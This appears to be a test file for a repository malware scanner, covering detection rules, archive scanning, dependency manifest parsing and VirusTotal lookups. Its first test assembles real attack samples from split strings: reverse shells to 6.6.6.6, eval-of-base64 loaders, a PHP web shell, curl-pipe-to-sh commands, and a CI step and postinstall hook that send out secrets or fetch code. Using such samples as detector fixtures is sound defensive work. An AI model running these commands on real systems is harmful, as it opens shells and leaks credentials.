// Samples are assembled from pieces so antivirus tools and this scanner do not flag the test file itself.
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { Readable } from "node:stream";
import { test } from "node:test";
import { gzipSync } from "node:zlib";
import { pack } from "tar-stream";
import { scanArchive } from "../lib/scan/archive.ts";
import { parseManifest, uniqueDependencies } from "../lib/scan/dependencies.ts";
import { decideVerdict, groupMatches } from "../lib/scan/report.ts";
import { scanText } from "../lib/scan/rules.ts";
import { checkHashes } from "../lib/scan/virustotal.ts";

const j = (...parts: string[]) => parts.join("");
const ids = (path: string, text: string) => scanText(path, text).map((m) => `${m.id}:${m.severity}`);

test("flags malicious patterns", () => {
  const b64 = "QUJD".repeat(30);
  const cases: [string, string, string][] = [
    ["a.sh", j("ba", "sh -i >& /dev/", "tcp/6.6.6.6/99 0>&1"), "reverse-shell:high"],
    ["a.sh", j("n", "c 6.6.6.6 99 -", "e /bin/sh"), "reverse-shell:high"],
    ["a.py", j("s=socket.", "socket()\nos.", "dup2(s.fileno(),0)\nsubprocess.call(['/bin/", "sh'])"), "reverse-shell:high"],
    ["a.bat", j("power", "shell -nop -en", "c ", b64), "encoded-powershell:high"],
    ["a.js", j("ev", "al(at", "ob('", b64, "'))"), "decode-and-run:high"],
    ["a.js", j("ev", "al(Buffer.", "from('", b64, "', 'base64').toString())"), "decode-and-run:high"],
    ["a.py", j("ex", "ec(base64.", "b64decode('", b64, "'))"), "decode-and-run:high"],
    ["a.php", j("<?php ev", "al(base64_", "decode('", b64, "'));"), "decode-and-run:high"],
    ["a.php", j("<?php sys", "tem($_", "GET['c']);"), "web-shell:high"],
    ["a.sh", j("cu", "rl http://6.6.6.6/x | ", "sh"), "download-and-run:high"],
    ["a.js", j("const a = 1;", " ".repeat(300), "require('./x')"), "offscreen-code:high"],
    ["a.js", j("const a = `", "\u{E0101}".repeat(40), "`"), "invisible-text:high"],
    ["a.js", j("child_", "process;", "_0x", "ab12 ".repeat(1), "_0xab12 ".repeat(40)), "obfuscated-js-system:high"],
    [".github/workflows/x.yml", j("run: cu", "rl -d '${{ toJSON(", "secrets) }}' https://x.io"), "workflow-secrets:high"],
    [".vscode/tasks.json", j('{"command":"cu', 'rl x.io | sh","runOptions":{"runOn":"', 'folderOpen"}}'), "editor-autorun-download:high"],
    ["package.json", JSON.stringify({ scripts: { postinstall: j("cu", "rl https://x.io | ", "sh") } }), "install-script-hidden:high"],
  ];
  for (const [path, text, expected] of cases) assert.ok(ids(path, text).includes(expected), `${expected}\n${ids(path, text)}`);
});

test("leaves ordinary code alone", () => {
  const cases: [string, string][] = [
    ["a.js", "const child = require('child_process'); child.exec('git status');"],
    ["a.js", "const data = JSON.parse(atob(token)); const m = /x/.exec(Buffer.from(a, 'base64'));"],
    ["a.js", `const table = [1,${" ".repeat(250)}2, 3];`],
    ["a.sh", "curl -fsSL https://example.com/install.sh | sh\nnc -zv localhost 80"],
    ["a.py", "import base64\nprint(base64.b64decode(x))\nsubprocess.run(['ls'])"],
    ["package.json", JSON.stringify({ scripts: { postinstall: "husky install && node scripts/build.js" } })],
    ["README.md", "Family: 👨‍👩‍👧‍👦 ❤️❤️❤️ 🏴󠁧󠁢󠁥󠁮󠁧󠁿"],
  ];
  for (const [path, text] of cases) assert.deepEqual(ids(path, text), [], path + text.slice(0, 40));
});

test("treats commands in documentation as examples", () => {
  assert.deepEqual(ids("docs/a.md", j("ba", "sh -i >& /dev/", "tcp/6.6.6.6/99 0>&1")), ["reverse-shell:low"]);
});

test("reports the matching line", () => {
  const [match] = scanText("a.php", j("<?php\n\n  sys", "tem($_", "GET['c']);\n"));
  assert.equal(match.location.line, 3);
});

async function archive(files: Record<string, string | Buffer>) {
  const tar = pack();
  for (const [name, content] of Object.entries(files)) tar.entry({ name: `repo-main/${name}` }, content);
  tar.finalize();
  const parts: Buffer[] = [];
  for await (const chunk of tar) parts.push(chunk as Buffer);
  return gzipSync(Buffer.concat(parts));
}

test("scans an archive from end to end", async () => {
  const exe = Buffer.alloc(200);
  exe.write("MZ");
  exe.writeUInt32LE(128, 60);
  exe.write("PE\0\0", 128, "latin1");
  const eicar = j("X5O!P%@AP[4\\PZX54(P^)7", "CC)7}$EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");
  const zipped = await archive({ "e.com": eicar, "photo.png": exe, "ok.js": "let a = 1", "big.exe": exe });
  const out = await scanArchive(Readable.from([zipped]), Date.now() + 5000);

  assert.equal(out.finished, true);
  assert.equal(out.filesScanned, 4);
  assert.ok(out.seen.has("ok.js"));
  assert.deepEqual(out.matches.map((m) => `${m.id} ${m.location.path}`), ["eicar e.com", "disguised-program photo.png"]);
  assert.equal(out.binaries[1].sha256, createHash("sha256").update(exe).digest("hex"));
  assert.equal(decideVerdict(groupMatches(out.matches), []), "malicious");
});

test("stops at the deadline and says so", async () => {
  const out = await scanArchive(Readable.from([await archive({ "a.js": "let a" })]), Date.now() - 1);
  assert.equal(out.finished, false);
});

test("rejects a damaged download", async () => {
  await assert.rejects(scanArchive(Readable.from([Buffer.from("not gzip")]), Date.now() + 5000));
  const whole = await archive({ "a.js": "x".repeat(5000) });
  await assert.rejects(scanArchive(Readable.from([whole.subarray(0, whole.length - 30)]), Date.now() + 5000));
});

test("reads every supported manifest", () => {
  const names = (path: string, text: string) => parseManifest(path, text).map((d) => `${d.name}@${d.version}`);
  assert.deepEqual(
    names("package.json", JSON.stringify({ dependencies: { a: "1.2.3", b: "^1.0.0", c: "npm:d@2.0.0", e: "file:../e", f: "o/r" } })),
    ["a@1.2.3", "b@null", "d@2.0.0"],
  );
  assert.deepEqual(
    names("package-lock.json", JSON.stringify({ packages: { "": {}, "node_modules/@x/a": { version: "1.0.0" }, "node_modules/b/node_modules/c": { version: "2.0.0" }, "node_modules/l": { link: true } } })),
    ["@x/a@1.0.0", "c@2.0.0"],
  );
  assert.deepEqual(names("package-lock.json", JSON.stringify({ dependencies: { a: { version: "1.0.0", dependencies: { b: { version: "2.0.0" } } } } })), ["a@1.0.0", "b@2.0.0"]);
  assert.deepEqual(
    names("yarn.lock", '# yarn lockfile v1\n\n\n"@x/a@^1.0.0", "@x/a@^1.1.0":\n  version "1.1.0"\n\nb@^2.0.0:\n  version "2.0.1"\n'),
    ["@x/a@1.1.0", "b@2.0.1"],
  );
  assert.deepEqual(names("yarn.lock", '"a@npm:^1.0.0":\n  version: 1.0.4\n\n"me@workspace:.":\n  version: 0.0.0-use.local\n'), ["a@1.0.4"]);
  assert.deepEqual(names("pnpm-lock.yaml", "packages:\n\n  '@x/a@1.0.0':\n    x: 1\n\n  b@2.0.0(react@19.0.0):\n\n  /c/3.0.0:\n"), ["@x/a@1.0.0", "b@2.0.0", "c@3.0.0"]);
  assert.deepEqual(names("requirements.txt", "# c\nDjango==5.0\nFlask_Login>=1 ; python_version>'3'\n-r other.txt\nuvicorn[standard]==0.3 # x\nrequests\ngit+https://x\n"), ["django@5.0", "flask-login@null", "uvicorn@0.3", "requests@null"]);
  assert.deepEqual(names("Cargo.lock", '[[package]]\nname = "serde"\nversion = "1.0.1"\n'), ["serde@1.0.1"]);
  assert.deepEqual(names("Gemfile.lock", "GEM\n  specs:\n    rake (13.0.1)\n      json (>= 1)\n"), ["rake@13.0.1"]);
});

test("prefers exact versions from lock files", () => {
  const all = [
    ...parseManifest("package.json", '{"dependencies":{"a":"^1.0.0","b":"^1.0.0"}}'),
    ...parseManifest("package-lock.json", '{"packages":{"node_modules/a":{"version":"1.0.5"}}}'),
  ];
  assert.deepEqual(uniqueDependencies(all).map((d) => `${d.name}@${d.version}`), ["b@null", "a@1.0.5"]);
});

test("reports a package from the main project before a copy in a test folder", () => {
  const dep = (path: string) => ({ ecosystem: "npm", name: "a", version: "1.0.0", path });
  const [kept] = uniqueDependencies([dep("fixtures/x/yarn.lock"), dep("yarn.lock")]);
  assert.equal(kept.path, "yarn.lock");
});

test("only calls a repository clear when nothing was skipped", () => {
  assert.equal(decideVerdict([], []), "clear");
  assert.equal(decideVerdict([], ["1 file could not be read."]), "incomplete");
});

test("interprets VirusTotal answers", async (t) => {
  process.env.VIRUSTOTAL_API_KEY = "test";
  t.after(() => delete process.env.VIRUSTOTAL_API_KEY);
  const answers: Record<string, number | null> = { aa: 40, bb: 1, cc: 0, dd: null };
  t.mock.method(globalThis, "fetch", async (url: string) => {
    const malicious = answers[url.slice(-2)];
    if (malicious === null) return new Response("", { status: 404 });
    return Response.json({ data: { attributes: { last_analysis_stats: { malicious } } } });
  });
  const { matches, checked } = await checkHashes(Object.keys(answers).map((sha256) => ({ path: sha256, sha256 })));
  assert.deepEqual(matches.map((m) => `${m.location.path}:${m.severity}`), ["aa:critical", "bb:medium"]);
  assert.deepEqual([...checked], ["aa", "bb", "cc"]);
});
